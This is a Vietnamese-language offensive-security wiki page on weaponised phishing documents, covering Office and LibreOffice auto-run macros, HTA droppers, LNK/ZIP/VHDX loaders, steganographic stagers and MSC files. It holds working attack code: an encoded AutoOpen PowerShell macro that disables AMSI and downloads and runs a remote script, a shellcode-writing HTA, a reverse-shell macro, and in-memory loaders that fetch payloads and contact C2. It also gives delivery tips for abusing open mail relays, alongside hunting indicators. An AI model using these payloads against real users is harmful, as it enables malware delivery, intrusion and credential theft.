# <span class="translation-source-anchor" id="phishing-files--documents"></span>Tệp và tài liệu lừa đảo

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="office-documents"></span>Tài liệu Office

Microsoft Word xác thực dữ liệu tệp trước khi mở tệp. Việc xác thực dữ liệu được thực hiện bằng cách nhận diện cấu trúc dữ liệu theo tiêu chuẩn OfficeOpenXML. Nếu xảy ra lỗi trong quá trình nhận diện cấu trúc dữ liệu, tệp đang được phân tích sẽ không mở được.

Thông thường, các tệp Word chứa macro sử dụng phần mở rộng `.docm`. Tuy nhiên, có thể đổi tên tệp bằng cách thay đổi phần mở rộng mà vẫn giữ khả năng thực thi macro của chúng.\
Ví dụ, tệp RTF vốn không hỗ trợ macro, nhưng tệp DOCM được đổi tên thành RTF vẫn sẽ được Microsoft Word xử lý và có thể thực thi macro.\
Các cơ chế và thành phần bên trong tương tự cũng áp dụng cho mọi phần mềm trong bộ Microsoft Office (Excel, PowerPoint, v.v.).

Bạn có thể dùng lệnh sau để kiểm tra những phần mở rộng nào sẽ được một số chương trình Office thực thi:

```bash
assoc | findstr /i "word excel powerp"
```

Các tệp DOCX tham chiếu đến mẫu từ xa (Tệp – Tùy chọn – Phần bổ trợ – Quản lý: Mẫu – Đi) có chứa macro cũng có thể “thực thi” macro.

### <span class="translation-source-anchor" id="external-image-load"></span>Tải hình ảnh bên ngoài

Đi tới: _Chèn --> Phần Nhanh --> Trường_\
_**Danh mục**: Liên kết và Tham chiếu, **Tên trường**: includePicture, và **Tên tệp hoặc URL**:_ http://<ip>/whatever

![Tài liệu Office - Tải hình ảnh bên ngoài: Đi tới: Chèn -- Phần Nhanh -- Trường](<../../images/image (155).png>)

Để phân tích một tài liệu nhận được thay vì tạo tài liệu, xem [Phân tích macro VBA: mã rác và UserForm](../basic-forensic-methodology/specific-software-file-type-tricks/office-file-analysis.md#vba-macro-analysis-junk-code-and-userforms).

### <span class="translation-source-anchor" id="macros-backdoor"></span>Cửa hậu bằng macro

Có thể sử dụng macro để chạy mã tùy ý từ tài liệu.

#### <span class="translation-source-anchor" id="autoload-functions"></span>Các hàm tự động tải

Chúng càng phổ biến thì càng có khả năng bị phần mềm diệt virus phát hiện.

- AutoOpen()
- Document_Open()

#### <span class="translation-source-anchor" id="macros-code-examples"></span>Ví dụ mã macro

```vba
Sub AutoOpen()
    CreateObject("WScript.Shell").Exec ("powershell.exe -nop -Windowstyle hidden -ep bypass -enc JABhACAAPQAgACcAUwB5AHMAdABlAG0ALgBNAGEAbgBhAGcAZQBtAGUAbgB0AC4AQQB1AHQAbwBtAGEAdABpAG8AbgAuAEEAJwA7ACQAYgAgAD0AIAAnAG0AcwAnADsAJAB1ACAAPQAgACcAVQB0AGkAbABzACcACgAkAGEAcwBzAGUAbQBiAGwAeQAgAD0AIABbAFIAZQBmAF0ALgBBAHMAcwBlAG0AYgBsAHkALgBHAGUAdABUAHkAcABlACgAKAAnAHsAMAB9AHsAMQB9AGkAewAyAH0AJwAgAC0AZgAgACQAYQAsACQAYgAsACQAdQApACkAOwAKACQAZgBpAGUAbABkACAAPQAgACQAYQBzAHMAZQBtAGIAbAB5AC4ARwBlAHQARgBpAGUAbABkACgAKAAnAGEAewAwAH0AaQBJAG4AaQB0AEYAYQBpAGwAZQBkACcAIAAtAGYAIAAkAGIAKQAsACcATgBvAG4AUAB1AGIAbABpAGMALABTAHQAYQB0AGkAYwAnACkAOwAKACQAZgBpAGUAbABkAC4AUwBlAHQAVgBhAGwAdQBlACgAJABuAHUAbABsACwAJAB0AHIAdQBlACkAOwAKAEkARQBYACgATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQAuAGQAbwB3AG4AbABvAGEAZABTAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADkAMgAuADEANgA4AC4AMQAwAC4AMQAxAC8AaQBwAHMALgBwAHMAMQAnACkACgA=")
End Sub
```

```vba
Sub AutoOpen()

  Dim Shell As Object
  Set Shell = CreateObject("wscript.shell")
  Shell.Run "calc"

End Sub
```

```vba
Dim author As String
author = oWB.BuiltinDocumentProperties("Author")
With objWshell1.Exec("powershell.exe -nop -Windowsstyle hidden -Command-")
 .StdIn.WriteLine author
 .StdIn.WriteBlackLines 1
```

```vba
Dim proc As Object
Set proc = GetObject("winmgmts:\\.\root\cimv2:Win32_Process")
proc.Create "powershell <beacon line generated>
```

#### <span class="translation-source-anchor" id="excel-workbook_open-with-payload-fragments-in-cells"></span>Excel `Workbook_Open` với các mảnh dữ liệu tải trọng trong ô

Macro `.xlsm` có thể lưu tệp thực thi đã mã hóa trong các ô của trang tính thay vì trong mã nguồn VBA. Trong ví dụ được báo cáo, `Workbook_Open` gọi một thủ tục nối chuỗi Base64 từ `Sheets("Sheet 1").Range("D11")` trở xuống cho đến ô trống, giải mã chuỗi, ghi tệp vào `%ProgramData%`, rồi khởi chạy tệp. Macro phải được bật hoặc được phép tự động chạy; đoạn trích chỉ cho thấy việc ghép lại dữ liệu từ các ô, chứ không có các hàm giải mã và ghi tệp.<sup>[[17]](#references)[[18]](#references)</sup>

```vba
Set payload_range = Sheets("Sheet 1").Range("D11")
Do While payload_range.Value <> ""
    base64_payload = base64_payload & payload_range.Value
    Set payload_range = payload_range.Offset(1, 0)
Loop
```

Quy trình được báo cáo chỉ ghi và khởi chạy tệp khi `Dir(payload) = ""`. Nếu đường dẫn đó đã tồn tại, quy trình sẽ bỏ qua cả hai thao tác trong những lần mở tiếp theo.<sup>[[17]](#references)</sup>

#### <span class="translation-source-anchor" id="manually-remove-metadata"></span>Xóa siêu dữ liệu theo cách thủ công

Đi tới **Tệp > Thông tin > Kiểm tra Tài liệu > Kiểm tra Tài liệu** để mở Trình kiểm tra Tài liệu. Nhấp vào **Kiểm tra** , sau đó nhấp vào **Xóa tất cả** bên cạnh **Thuộc tính Tài liệu và Thông tin Cá nhân**.

#### <span class="translation-source-anchor" id="doc-extension"></span>Phần mở rộng Doc

Khi hoàn tất, chọn danh sách thả xuống **Lưu dưới dạng** , đổi định dạng từ **`.docx`** thành **Word 97-2003 `.doc`**.\
Hãy làm vậy vì bạn **không thể lưu macro bên trong tệp `.docx`** và có **định kiến** **xung quanh** phần mở rộng hỗ trợ macro **`.docm`** (ví dụ: biểu tượng hình thu nhỏ có dấu `!` rất lớn, và một số cổng email/web chặn hoàn toàn các tệp này). Vì vậy, phần mở rộng **`.doc` cũ là lựa chọn thỏa hiệp tốt nhất**.

#### <span class="translation-source-anchor" id="malicious-macros-generators"></span>Công cụ tạo macro độc hại

- macOS
  - [**macphish**](https://github.com/cldrn/macphish)
  - [**Trình tạo Macro Mythic**](https://github.com/cedowens/Mythic-Macro-Generator)

## <span class="translation-source-anchor" id="libreoffice-odt-auto-run-macros-basic"></span>Macro tự chạy LibreOffice ODT (Basic)

Tài liệu LibreOffice Writer có thể nhúng macro Basic và tự động thực thi khi mở tệp bằng cách gắn macro vào sự kiện **Mở tài liệu** (Công cụ → Tùy chỉnh → Sự kiện → Mở tài liệu → Macro…).<sup>[[1]](#references)</sup> Một macro reverse shell đơn giản trông như sau:

```vb
Sub Shell
    Shell("cmd /c powershell -enc BASE64_PAYLOAD"""")
End Sub
```

Lưu ý dấu ngoặc kép được nhân đôi (`""`) bên trong chuỗi – LibreOffice Basic dùng chúng để thoát dấu ngoặc kép theo nghĩa đen, vì vậy các payload kết thúc bằng `...==""")` sẽ giữ cân bằng cả lệnh bên trong lẫn đối số Shell.

Mẹo gửi:

- Lưu dưới dạng `.odt` và gắn macro vào sự kiện tài liệu để macro chạy ngay khi tệp được mở.
- Khi gửi email bằng `swaks`, hãy dùng `--attach @resume.odt` (cần có `@` để gửi nội dung tệp, chứ không phải chuỗi tên tệp, dưới dạng tệp đính kèm). Điều này rất quan trọng khi lợi dụng các máy chủ SMTP chấp nhận người nhận `RCPT TO` bất kỳ mà không xác thực.

## <span class="translation-source-anchor" id="hta-files"></span>Tệp HTA

HTA là một chương trình Windows **kết hợp HTML và các ngôn ngữ lập trình kịch bản (chẳng hạn như VBScript và JScript)**. Nó tạo giao diện người dùng và chạy như một ứng dụng “được tin cậy hoàn toàn”, không chịu các giới hạn từ mô hình bảo mật của trình duyệt.

HTA được thực thi bằng **`mshta.exe`**, thường được **cài đặt** cùng với **Internet Explorer**, khiến **`mshta` phụ thuộc vào IE**. Vì vậy, nếu Internet Explorer đã bị gỡ cài đặt, HTA sẽ không thể thực thi.

```html
<--! Basic HTA Execution -->
<html>
  <head>
    <title>Hello World</title>
  </head>
  <body>
    <h2>Hello World</h2>
    <p>This is an HTA...</p>
  </body>

  <script language="VBScript">
    Function Pwn()
      Set shell = CreateObject("wscript.Shell")
      shell.run "calc"
    End Function

    Pwn
  </script>
</html>
```

```html
<--! Cobal Strike generated HTA without shellcode -->
<script language="VBScript">
  Function var_func()
  	var_shellcode = "<shellcode>"

  	Dim var_obj
  	Set var_obj = CreateObject("Scripting.FileSystemObject")
  	Dim var_stream
  	Dim var_tempdir
  	Dim var_tempexe
  	Dim var_basedir
  	Set var_tempdir = var_obj.GetSpecialFolder(2)
  	var_basedir = var_tempdir & "\" & var_obj.GetTempName()
  	var_obj.CreateFolder(var_basedir)
  	var_tempexe = var_basedir & "\" & "evil.exe"
  	Set var_stream = var_obj.CreateTextFile(var_tempexe, true , false)
  	For i = 1 to Len(var_shellcode) Step 2
  	    var_stream.Write Chr(CLng("&H" & Mid(var_shellcode,i,2)))
  	Next
  	var_stream.Close
  	Dim var_shell
  	Set var_shell = CreateObject("Wscript.Shell")
  	var_shell.run var_tempexe, 0, true
  	var_obj.DeleteFile(var_tempexe)
  	var_obj.DeleteFolder(var_basedir)
  End Function

  var_func
  self.close
</script>
```

## <span class="translation-source-anchor" id="fake-attachment-cards-in-html-email"></span>Thẻ tệp đính kèm giả trong email HTML

Email HTML có thể giả lập thẻ xem trước tệp đính kèm gốc của nhà cung cấp dịch vụ thay vì đính kèm tệp thật. Talos ghi nhận một thẻ Gmail được dựng lại từ bốn phần MIME PNG nội tuyến mã hóa Base64. Toàn bộ phần tử trực quan có thể tương tác được bọc trong một thẻ neo, và một giá trị người nhận trong `?m=<target-id>` cho phép theo dõi từng người nhận. Liên kết bắt đầu bằng `//` thay vì `http://` hoặc `https://`; trình duyệt phân giải dạng URL tương đối theo giao thức này, nhưng các công cụ trích xuất URL chỉ nhận diện URL đầy đủ có thể bỏ sót.<sup>[[11]](#references)</sup>

Trong quá trình phân tích, hãy kiểm tra MIME thô thay vì tin vào danh sách tệp đính kèm được hiển thị. Dựng lại cách các phần hình ảnh nội tuyến tạo thành thẻ trực quan, xác định thẻ neo bao quanh nó và chuẩn hóa các giá trị `href` tương đối theo giao thức trước khi trích xuất URL.<sup>[[11]](#references)</sup>

Để tìm hiểu về giả mạo người gửi ở phong bì/tiêu đề và kiểm tra căn chỉnh DMARC, xem [Biện pháp đối phó với giả mạo email SMTP](../../network-services-pentesting/pentesting-smtp/index.html#spf-pass-with-an-unaligned-visible-sender).

## <span class="translation-source-anchor" id="forcing-ntlm-authentication"></span>Ép buộc xác thực NTLM

Có một số cách để **"ép buộc từ xa" quá trình xác thực NTLM**, ví dụ: bạn có thể thêm **hình ảnh vô hình** vào email hoặc HTML mà người dùng sẽ truy cập (thậm chí MitM qua HTTP?). Hoặc gửi cho nạn nhân **địa chỉ của các tệp** có thể **kích hoạt** quá trình **xác thực** chỉ bằng cách **mở thư mục.**

**Xem các ý tưởng này và nhiều nội dung khác trên các trang sau:**


{{#ref}}
../../windows-hardening/active-directory-methodology/printers-spooler-service-abuse.md
{{#endref}}


{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="ntlm-relay"></span>Chuyển tiếp NTLM

Đừng quên rằng bạn không chỉ có thể đánh cắp hàm băm hoặc thông tin xác thực mà còn có thể **thực hiện các cuộc tấn công chuyển tiếp NTLM**:

- [**Các cuộc tấn công chuyển tiếp NTLM**](../pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#ntlm-relay-attack)
- [**AD CS ESC8 (chuyển tiếp NTLM đến chứng chỉ)**](../../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8)

## <span class="translation-source-anchor" id="lnk-to-ftpexe-local-command-staging"></span>Tạo giai đoạn lệnh cục bộ bằng LNK tới `ftp.exe`

Lối tắt có thể khởi chạy `ftp.exe -s:icon.ico` với tệp lệnh dạng văn bản được ngụy trang bằng phần mở rộng hình ảnh.<sup>[[12]](#references)</sup> Tùy chọn `-s:` đọc các lệnh FTP cục bộ; trên Windows 8 trở lên, tệp đó phải được mã hóa UTF-8.<sup>[[13]](#references)</sup> Một dòng bắt đầu bằng `!` sẽ chạy lệnh cục bộ thông qua `cmd /c`, mà không gửi lệnh đó đến máy chủ FTP. Không cần kết nối FTP để thực hiện theo đường dẫn thực thi cục bộ này.<sup>[[14]](#references)</sup> Trong chuỗi tấn công được báo cáo, tập lệnh FTP gọi đến tệp lệnh thứ hai. Toàn bộ dòng `!` mới quan trọng: chỉ dùng `!more res.ico` sẽ hiển thị tệp, còn chuyển đầu ra qua dấu ống dẫn đến `cmd` sẽ thực thi nội dung của tệp.<sup>[[12]](#references)[[14]](#references)</sup>

Chuỗi tấn công tương tự sử dụng một tác vụ định kỳ để đọc lại tệp lệnh có thể ghi, thay vì cài đặt một tệp thực thi mới cho mỗi lần cập nhật. Thao tác của tác vụ là `conhost --headless cmd /c more C:\Users\Public\Music\err.log|cmd`; tệp chứa một lệnh tải hướng dẫn khi được chạy. Một biến thể liên quan đã tải xuống tệp lệnh thay thế trước khi tác vụ được lên lịch chạy. Tệp phải tồn tại và có thể đọc được khi tác vụ được kích hoạt; `conhost` không nâng quyền của tác vụ vượt quá mã thông báo người dùng đã cấu hình.<sup>[[12]](#references)</sup> Xem [thực thi tác vụ đã lên lịch](../../windows-hardening/lateral-movement/atexec.md) để biết cơ chế hoạt động của tác vụ.

## <span class="translation-source-anchor" id="vhdx-shortcut-with-hidden-msi-and-decoy-document"></span>Lối tắt VHDX chứa MSI ẩn và tài liệu đánh lạc hướng

VHDX được gắn kết có thể hiển thị một LNK dễ thấy, đồng thời ẩn một MSI và một bảng tính đánh lạc hướng trong cùng ổ đĩa. Trong chuỗi tấn công được báo cáo, LNK sử dụng `cmd.exe /c Visa_Details.msi & Attachment-2.xls`. Dấu phân cách `&` mở tài liệu đánh lạc hướng ngay cả khi lệnh cài đặt thất bại; việc tài liệu mở ra không chứng minh rằng quá trình cài đặt đã thành công. Đây là một biến thể trong cách phát tán của [thực thi hành động tùy chỉnh MSI](../../windows-hardening/windows-local-privilege-escalation/create-msi-with-wix.md), chứ bản thân nó không phải là hành vi leo thang đặc quyền MSI.<sup>[[12]](#references)</sup>

Với MSI này, `CustomAction.Type` **194** kết hợp một EXE được lưu trong bảng `Binary` (**2**) với cờ bỏ qua mã trả về (**64**) và chạy bất đồng bộ (**128**). Tổ hợp **64 + 128** có nghĩa là Windows Installer không chờ EXE chạy xong; chỉ riêng cờ 128 sẽ khiến chương trình chờ đến cuối chuỗi.<sup>[[15]](#references)[[16]](#references)</sup> Hãy kiểm tra `Source` của hành động so với bảng `Binary` và vị trí của nó trong `InstallExecuteSequence` trước khi quy kết việc thực thi cho EXE được nhúng đó.<sup>[[12]](#references)[[15]](#references)</sup> Một [đường dẫn UNC WebDAV có thể cung cấp MSI từ xa](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-msi-from-a-webdav-unc-path), nhưng đó là một điểm xâm nhập khác.

## <span class="translation-source-anchor" id="lnk-loaders--zip-embedded-payloads-fileless-chain"></span>Trình tải LNK + tải trọng nhúng trong ZIP (chuỗi tấn công không tệp)

Các chiến dịch có hiệu quả cao gửi một tệp ZIP chứa hai tài liệu mồi nhử hợp pháp (PDF/DOCX) và một tệp .lnk độc hại. Mánh khóe là trình tải PowerShell thực sự được lưu bên trong các byte thô của ZIP, sau một dấu mốc duy nhất; tệp .lnk sẽ trích xuất rồi chạy hoàn toàn trong bộ nhớ.<sup>[[2]](#references)</sup>

Luồng điển hình được triển khai bằng lệnh PowerShell một dòng trong tệp .lnk:

1) Tìm tệp ZIP gốc trong các đường dẫn phổ biến: Desktop, Downloads, Documents, %TEMP%, %ProgramData% và thư mục cha của thư mục làm việc hiện tại.
2) Đọc các byte của ZIP và tìm dấu mốc được mã hóa cứng (ví dụ: xFIQCV). Mọi nội dung sau dấu mốc là tải trọng PowerShell được nhúng.
3) Sao chép ZIP vào %ProgramData%, giải nén tại đó và mở tệp .docx mồi nhử để tạo vẻ hợp pháp.
4) Vượt qua AMSI cho tiến trình hiện tại: `[System.Management.Automation.AmsiUtils]::amsiInitFailed = $true`
5) Giải rối giai đoạn tiếp theo (ví dụ: xóa mọi ký tự #) rồi thực thi trong bộ nhớ.

Khung lệnh PowerShell mẫu để trích xuất và chạy giai đoạn được nhúng:

```powershell
$marker   = [Text.Encoding]::ASCII.GetBytes('xFIQCV')
$paths    = @(
  "$env:USERPROFILE\Desktop", "$env:USERPROFILE\Downloads", "$env:USERPROFILE\Documents",
  "$env:TEMP", "$env:ProgramData", (Get-Location).Path, (Get-Item '..').FullName
)
$zip = Get-ChildItem -Path $paths -Filter *.zip -ErrorAction SilentlyContinue -Recurse | Sort-Object LastWriteTime -Descending | Select-Object -First 1
if(-not $zip){ return }
$bytes = [IO.File]::ReadAllBytes($zip.FullName)
$idx   = [System.MemoryExtensions]::IndexOf($bytes, $marker)
if($idx -lt 0){ return }
$stage = $bytes[($idx + $marker.Length) .. ($bytes.Length-1)]
$code  = [Text.Encoding]::UTF8.GetString($stage) -replace '#',''
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
Invoke-Expression $code
```

Ghi chú
- Quá trình phát tán thường lợi dụng các miền con PaaS uy tín (ví dụ: *.herokuapp.com) và có thể kiểm soát việc phân phối tải trọng (cung cấp ZIP lành tính dựa trên IP/UA).
- Giai đoạn tiếp theo thường giải mã shellcode dạng base64/XOR và thực thi thông qua Reflection.Emit + VirtualAlloc để giảm thiểu dấu vết trên ổ đĩa.

Cơ chế duy trì hiện diện được sử dụng trong cùng chuỗi tấn công
- Chiếm quyền TypeLib COM của điều khiển Microsoft Web Browser để IE/Explorer hoặc bất kỳ ứng dụng nào nhúng điều khiển này tự động khởi chạy lại tải trọng.<sup>[[2]](#references)[[4]](#references)</sup> Xem chi tiết và các lệnh có thể sử dụng ngay tại đây:

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/com-hijacking.md
{{#endref}}

Hunting/IOCs
- Các tệp ZIP có chuỗi dấu mốc ASCII (ví dụ: xFIQCV) được nối vào dữ liệu lưu trữ.
- Tệp .lnk liệt kê các thư mục cha/thư mục người dùng để tìm ZIP và mở tài liệu mồi nhử.
- Can thiệp AMSI thông qua `[System.Management.Automation.AmsiUtils]::amsiInitFailed`.
- Các luồng trao đổi công việc kéo dài, kết thúc bằng những liên kết được lưu trữ trên các miền PaaS đáng tin cậy.

## <span class="translation-source-anchor" id="lnk-decoy-first-staging--scheduled-task-persistence--trusted-cpl-side-loading"></span>Tệp LNK mở mồi nhử trước → duy trì hiện diện bằng tác vụ đã lên lịch → nạp cạnh CPL đáng tin cậy

Một kiểu thường gặp khác là **tệp `.lnk` giả dạng tài liệu** , lập tức mở một nội dung nhử lành tính trong khi âm thầm triển khai chuỗi tấn công thực sự ở chế độ nền.<sup>[[3]](#references)</sup>

Quy trình được ghi nhận:
1. Lối tắt **giả dạng tệp PDF** và dùng `conhost.exe` hoặc một tiến trình trung gian tương tự để khởi chạy trình tải xuống PowerShell đã bị làm rối.
2. PowerShell phân tách các mã thông báo dễ nhận biết (`iw''r`, `g''c''i`, `r''e''n`, `c''p''i`, `&(g''cm sch*)`), khiến các biện pháp phát hiện đơn giản tìm kiếm `iwr`, `gci`, `ren`, `cpi` hoặc `schtasks` bỏ sót lệnh này.
3. Trình tải giai đoạn đầu tải **tài liệu mồi nhử trước**, mở tài liệu đó cho nạn nhân xem rồi tái tạo các tệp độc hại trong chế độ nền.
4. Payload có thể được ghi bằng **phần mở rộng giả** , sau đó được đổi tên bằng cách loại bỏ các ký tự đệm, trì hoãn thời điểm xuất hiện của các tệp `.exe` / `.cpl` dễ nhận diện.
5. Duy trì hiện diện bằng **tác vụ đã lên lịch theo phút** , khởi chạy một tệp nhị phân máy chủ đáng tin cậy từ đường dẫn mà người dùng có quyền ghi.

Một số dấu hiệu tối thiểu để săn tìm theo mẫu này:

```powershell
# Suspicious split-token PowerShell seen in LNK chains
iw''r
r''e''n
&(g''cm sch*) /create /Sc minute /tn GoogleErrorReport /tr "$env:PUBLIC\Fondue"
```

Một bố cục dàn dựng hữu ích cần nhận diện là:
- `C:\Users\Public\<decoy>.pdf`
- `C:\Users\Public\<trusted>.exe`
- `C:\Users\Public\<malicious>.cpl` hoặc `.dll`
- `C:\Windows\Tasks\<blob>.dat`

### <span class="translation-source-anchor" id="why-the-second-stage-is-stealthy"></span>Vì sao giai đoạn thứ hai khó bị phát hiện

Trong nghiên cứu tình huống của Rapid7, tác vụ đã lên lịch liên tục khởi chạy **`Fondue.exe`** từ `C:\Users\Public\`. Vì **`APPWIZ.cpl`** được đặt cùng thư mục với nó và xuất **`RunFODW`**, tệp nhị phân Microsoft đáng tin cậy đã nạp lén CPL của kẻ tấn công thay vì bản hệ thống hợp lệ.

Sau đó, CPL:
- Đọc một khối dữ liệu **AES-256-CBC** từ `C:\Windows\Tasks\editor.dat`
- Giải mã khối dữ liệu đó thông qua **Windows CNG / `bcrypt.dll`**
- Cấp phát bộ nhớ có thể thực thi và sao chép shellcode đã giải mã
- Thực thi gián tiếp bằng cách truyền con trỏ shellcode làm hàm callback cho **`EnumUILanguagesW`**

Bước cuối cùng này đáng được săn tìm riêng: phần mềm độc hại thường tránh nhảy trực tiếp kiểu `((void(*)())buf)()` mà thay vào đó lạm dụng một **WinAPI hợp lệ có nhận hàm callback** để chuyển luồng thực thi.

Payload được giải mã trong chiến dịch này là shellcode **Donut** , sau đó ánh xạ toàn bộ PE cuối cùng vào bộ nhớ và vá **AMSI/WLDP/ETW** trong tiến trình hiện tại trước khi bàn giao quyền thực thi. Để biết thêm về nạp lén và xử lý hậu kỳ trong bộ nhớ, hãy xem:

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/dll-hijacking/README.md
{{#endref}}

{{#ref}}
../../windows-hardening/av-bypass.md
{{#endref}}

Các hướng săn tìm thực tiễn:
- `.lnk` khởi chạy `powershell.exe` hoặc `conhost.exe`, rồi mở một tài liệu mồi hiển thị rõ ràng.
- Các lượt tải xuống tồn tại ngắn đến **`C:\Users\Public\`** , sau đó đổi tên ngay từ các phần mở rộng vô nghĩa.
- Các tác vụ đã lên lịch có tên chung chung như `GoogleErrorReport`, chạy từ **thư mục mà người dùng có quyền ghi**.
- Các tệp nhị phân đáng tin cậy nạp các tệp **`.cpl` / `.dll`** từ cùng một thư mục không thuộc hệ thống.
- Các khối văn bản Base64 được ghi vào **`C:\Windows\Tasks\`** , rồi được mô-đun nạp lén đọc.

Để tải applet từ xa trực tiếp thay vì cài phụ CPL cục bộ, hãy xem [Các applet trong Bảng điều khiển qua WebDAV](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-control-panel-applets-over-webdav).

## <span class="translation-source-anchor" id="steganography-delimited-payloads-in-images-powershell-stager"></span>Payload được phân định bằng kỹ thuật giấu dữ liệu trong hình ảnh (trình tải PowerShell)

Các chuỗi tải mới đây phân phối JavaScript/VBS bị làm rối, giải mã rồi chạy một trình tải PowerShell dạng Base64. Trình tải này tải xuống một hình ảnh (thường là GIF) chứa DLL .NET được mã hóa Base64, ẩn dưới dạng văn bản thuần giữa các dấu đánh dấu đầu và cuối duy nhất. Tập lệnh tìm các dấu phân cách này (ví dụ ghi nhận thực tế: «<<sudo_png>> … <<sudo_odt>>>»), trích xuất phần văn bản nằm giữa, giải mã Base64 thành byte, tải assembly vào bộ nhớ và gọi một phương thức entry đã biết cùng với URL C2.<sup>[[5]](#references)</sup>

Quy trình
- Giai đoạn 1: Dropper JS/VBS trong tệp lưu trữ → giải mã Base64 nhúng → khởi chạy trình nạp giai đoạn PowerShell với -nop -w hidden -ep bypass.
- Giai đoạn 2: Trình nạp giai đoạn PowerShell → tải xuống hình ảnh, trích xuất Base64 được phân cách bằng dấu mốc, tải DLL .NET vào bộ nhớ và gọi phương thức của nó (ví dụ: VAI), truyền URL C2 và các tùy chọn.
- Giai đoạn 3: Trình nạp lấy tải trọng cuối cùng và thường tiêm nó bằng kỹ thuật process hollowing vào một tệp nhị phân đáng tin cậy (thường là MSBuild.exe).<sup>[[7]](#references)[[8]](#references)</sup> Tìm hiểu thêm về kỹ thuật process hollowing và thực thi ủy nhiệm qua tiện ích đáng tin cậy tại đây:

{{#ref}}
../../reversing/common-api-used-in-malware.md
{{#endref}}

Ví dụ PowerShell trích xuất DLL từ hình ảnh và gọi phương thức .NET trong bộ nhớ:

<details>
<summary>Trình trích xuất tải trọng stego và trình nạp PowerShell</summary>

```powershell
# Download the carrier image and extract a Base64 DLL between custom markers, then load and invoke it in-memory
param(
  [string]$Url    = 'https://example.com/payload.gif',
  [string]$StartM = '<<sudo_png>>',
  [string]$EndM   = '<<sudo_odt>>',
  [string]$EntryType = 'Loader',
  [string]$EntryMeth = 'VAI',
  [string]$C2    = 'https://c2.example/payload'
)
$img = (New-Object Net.WebClient).DownloadString($Url)
$start = $img.IndexOf($StartM)
$end   = $img.IndexOf($EndM)
if($start -lt 0 -or $end -lt 0 -or $end -le $start){ throw 'markers not found' }
$b64 = $img.Substring($start + $StartM.Length, $end - ($start + $StartM.Length))
$bytes = [Convert]::FromBase64String($b64)
$asm = [Reflection.Assembly]::Load($bytes)
$type = $asm.GetType($EntryType)
$method = $type.GetMethod($EntryMeth, [Reflection.BindingFlags] 'Public,Static,NonPublic')
$null = $method.Invoke($null, @($C2, $env:PROCESSOR_ARCHITECTURE))
```

</details>

Ghi chú
- Đây là ATT&CK T1027.003 (steganography/ẩn dấu mốc).<sup>[[6]](#references)</sup> Các chiến dịch khác nhau sử dụng dấu mốc khác nhau.
- Kỹ thuật né tránh AMSI/ETW và giải xáo trộn chuỗi thường được áp dụng trước khi tải assembly.
- Săn tìm: quét hình ảnh đã tải xuống để tìm các dấu phân cách đã biết; xác định các tiến trình PowerShell truy cập hình ảnh rồi lập tức giải mã các khối dữ liệu Base64.

Xem thêm các công cụ stego và kỹ thuật trích xuất:

{{#ref}}
../../stego/workflow/README.md#quick-triage-checklist
{{#endref}}

## <span class="translation-source-anchor" id="jsvbs-droppers--base64-powershell-staging"></span>Dropper JS/VBS → tạo giai đoạn PowerShell bằng Base64

Một giai đoạn đầu thường gặp là tệp `.js` hoặc `.vbs` nhỏ, bị làm rối mạnh, được gửi trong một tệp lưu trữ. Mục đích duy nhất của nó là giải mã chuỗi Base64 nhúng và khởi chạy PowerShell với `-nop -w hidden -ep bypass` để khởi tạo giai đoạn tiếp theo qua HTTPS.<sup>[[5]](#references)</sup>

Logic khung (trừu tượng):
- Đọc nội dung tệp của chính nó
- Tìm khối Base64 nằm giữa các chuỗi rác
- Giải mã thành PowerShell ASCII
- Thực thi bằng `wscript.exe`/`cscript.exe` gọi `powershell.exe`

Dấu hiệu săn tìm
- Tệp đính kèm JS/VBS trong tệp lưu trữ khởi chạy `powershell.exe` với `-enc`/`FromBase64String` trong dòng lệnh.
- `wscript.exe` khởi chạy `powershell.exe -nop -w hidden` từ các đường dẫn thư mục tạm của người dùng.

## <span class="translation-source-anchor" id="msc-documents-as-execution-containers-grimresource"></span>Tài liệu MSC làm vùng chứa thực thi (GrimResource)

Các tệp Microsoft Management Console (`.msc`) là định nghĩa bảng điều khiển XML, thường được mở bằng `mmc.exe`. **GrimResource** lợi dụng tham chiếu `StringTable` đến tài nguyên `apds.dll` có chứa một kỹ thuật XSS cũ, vì vậy khi người dùng mở bảng điều khiển được tạo thủ công, JavaScript sẽ chạy bên trong `mmc.exe`. Các mẫu được ghi nhận kết hợp kỹ thuật làm rối dựa trên `transformNode` với **DotNetToJScript** để khởi tạo tải trọng .NET mà không dùng đường thực thi macro Office thông thường.<sup>[[9]](#references)</sup>

Để phân tích tĩnh ban đầu, hãy xem tệp MSC không đáng tin cậy dưới dạng văn bản và **đừng** nhấp đúp vào tệp đó:<sup>[[9]](#references)</sup>

```bash
file lure.msc
xmllint --format lure.msc > lure.formatted.xml
grep -Eina 'apds\.dll|res://|StringTable|transformNode|ActiveXObject|FromBase64String' lure.formatted.xml
strings -el lure.msc | grep -Ei 'powershell|cmd\.exe|http|base64'
```

Các dấu hiệu runtime có giá trị cao gồm `mmc.exe` tải CLR hoặc thành phần script, tạo kết nối mạng hoặc khởi chạy `powershell.exe`, `cmd.exe`, `wscript.exe`, `cscript.exe`, `mshta.exe`, `rundll32.exe` hoặc một tệp thực thi bất thường. Định dạng này hợp lệ, vì vậy các quy tắc phát hiện nên đối chiếu **nguồn gốc + nội dung XML/script đáng ngờ + hành vi của `mmc.exe`** thay vì chặn mọi tệp MSC.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="pdfqr-redirectors-and-payload-gating"></span>Tệp PDF/QR chuyển hướng và cơ chế kiểm soát tải trọng

